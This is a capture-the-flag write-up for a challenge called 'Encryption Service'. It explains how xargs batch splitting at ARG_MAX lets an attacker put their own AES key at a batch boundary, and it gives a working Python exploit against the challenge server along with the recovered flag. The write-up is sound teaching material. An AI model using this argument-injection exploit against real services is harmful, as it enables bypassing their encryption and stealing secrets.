# Encryption Service Writeup

**Category:** Misc
**Points:** 500
**Author:** White

## TL;DR

Abuse `xargs` batch splitting to inject our own encryption key, then decrypt the flag with that known key.

## The Challenge

We're given an "encryption service" that:
1. Generates a random AES key
2. Takes our input
3. Appends the flag to our input
4. Encrypts everything and gives us the ciphertext

The catch? They "forgot to make decryption" - so we just get encrypted output with no way to decrypt it. Or do we?

## Looking at the Source

Let's check out `run.sh`:

```bash
#!/bin/sh
OUTFILE="/tmp/input.txt"

# Generate random 32-hex key (16 bytes)
head -c 16 /dev/urandom | od -An -tx1 | tr -d ' ' > "$OUTFILE"

echo "Welcome to the encryption service"
echo "Please put in all your plaintexts"
echo "End with EOF"

while true; do
    read -r line
    if [ "$line" = "EOF" ]; then
        break
    fi
    echo "$line" >> "$OUTFILE"
done

echo "As a bonus we will also encrypt the flag for you"
cat /flag.txt >> "$OUTFILE"

echo "Here is the encryption."
echo "$(cat "$OUTFILE" | xargs /app/enc.py)"
```

And `enc.py`:

```python
#!/usr/local/bin/python3
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from Crypto.Util.Padding import pad

def main():
    # arg1 = hex key (must be 32 hex chars = 16 bytes)
    key_hex = sys.argv[1]
    key = bytes.fromhex(key_hex)

    if len(key) != 16:
        sys.exit(1)

    # arg2..N = plaintext (joined with newlines)
    pt = "\n".join(sys.argv[2:]).encode()

    iv = get_random_bytes(16)
    cipher = AES.new(key, AES.MODE_CBC, iv)
    ct = cipher.encrypt(pad(pt, AES.block_size))

    print(iv.hex() + ct.hex())
```

So the flow is:
1. Random key goes to line 1 of the file
2. Our input goes on subsequent lines
3. Flag gets appended at the end
4. Everything gets piped through `xargs` to `enc.py`

## The Vulnerability: xargs Batch Splitting

Here's the key insight that makes this exploitable: **`xargs` doesn't always run the command once**.

When you pipe a lot of data through `xargs`, it hits a limit called `ARG_MAX` (typically ~128KB on Linux). When this happens, `xargs` splits the work into multiple batches and runs the command multiple times!

Let's trace through what happens:

**Normal case (small input):**
```
File contents:
  Line 0: a1b2c3d4... (random key)
  Line 1: hello
  Line 2: world
  Line 3: uoftctf{...} (flag)

xargs runs: enc.py a1b2c3d4... hello world uoftctf{...}
  → argv[1] = random key
  → argv[2:] = our input + flag (plaintext)
```

Everything gets encrypted with the random key. We can't decrypt it. Sad.

**But what if we send A LOT of data?**

```
File contents:
  Line 0: a1b2c3d4... (random key)
  Lines 1-3970: padding...
  Line 3971: 00000000000000000000000000000000 (OUR key!)
  Lines 3972+: more stuff...
  Last line: uoftctf{...} (flag)

xargs hits ARG_MAX after ~3971 arguments and SPLITS:

Batch 0: enc.py a1b2c3d4... [lines 1-3970]
  → Uses random key, encrypts our padding

Batch 1: enc.py 00000000... [lines 3972+] [flag]
  → Uses OUR key (all zeros), encrypts remaining content INCLUDING THE FLAG!
```

Since batch 1 uses our known key, we can decrypt it!

## Finding the Magic Number

Through testing, I found that `xargs` on the server splits at around **3971 arguments**. This means:
- Batch 0 contains arguments 0-3970 (the random key + 3970 of our lines)
- Batch 1 starts at argument 3971

So we need to put our fake key at **line 3971** of the file (which is our 3970th line of input, since line 0 is the server's key).

## The Exploit

```python
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import socket

# Our known key (32 hex zeros = 16 null bytes)
my_key_hex = "00000000000000000000000000000000"
my_key = bytes.fromhex(my_key_hex)

# Valid hex padding (so batch 0 doesn't error)
padding = "11111111111111111111111111111111"

# Connect to service
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("34.86.4.154", 5000))

# Receive welcome message
data = b""
while b"EOF" not in data:
    data += s.recv(1024)

lines = []

# Send 3970 padding lines to fill batch 0
for i in range(3970):
    lines.append(padding)

# Our key at position 3971 - this becomes batch 1's key!
lines.append(my_key_hex)

# Some extra content for batch 1
lines.append("MARKER")
for i in range(50):
    lines.append(padding)

lines.append("EOF")

s.sendall(("\n".join(lines) + "\n").encode())

# Receive encrypted output
data = b""
while True:
    try:
        chunk = s.recv(8192)
        if not chunk:
            break
        data += chunk
    except:
        break
s.close()

# Parse hex ciphertext from output
output = data.decode()
hex_content = "".join(c for c in output.split("encryption.")[1] if c in '0123456789abcdef')
ct_bytes = bytes.fromhex(hex_content)

# Scan for content we can decrypt with our key
for offset in range(0, len(ct_bytes) - 64, 16):
    iv = ct_bytes[offset:offset+16]
    ct = ct_bytes[offset+16:]

    try:
        cipher = AES.new(my_key, AES.MODE_CBC, iv)
        pt = unpad(cipher.decrypt(ct), AES.block_size)

        if b"uoftctf" in pt.lower():
            print(f"FLAG: {pt}")
            break
    except:
        pass
```

## Running It

```
$ python3 exploit.py
[+] Found FLAG at offset 131728
Full content: b'111...111\nuoftctf{x4rgs_d03sn7_run_in_0n3_pr0c3ss}'

FLAG: uoftctf{x4rgs_d03sn7_run_in_0n3_pr0c3ss}
```

## The Flag

```
uoftctf{x4rgs_d03sn7_run_in_0n3_pr0c3ss}
```

Which decodes to: **"xargs doesn't run in one process"** - a perfect description of the vulnerability!

## Key Takeaways

1. **`xargs` is sneaky** - it can split execution into multiple batches when you exceed `ARG_MAX`
2. **The first argument of each batch becomes `argv[1]`** - if you can control what's at a batch boundary, you control that batch's "key" parameter
3. **Always check how shell commands handle large inputs** - edge cases in command-line tools can lead to unexpected behavior

## Why This Works

The challenge authors probably expected `xargs` to run `enc.py` once with all arguments. But `xargs` is designed to handle cases where the argument list is too long, and it does so by splitting into batches. Each batch is a fresh execution with its own `argv[1]`.

By calculating exactly where the split happens and placing our known key there, we effectively hijack batch 1's encryption key. The flag ends up in batch 1, encrypted with our key, and we can decrypt it trivially.

Pretty neat, right? 🎉
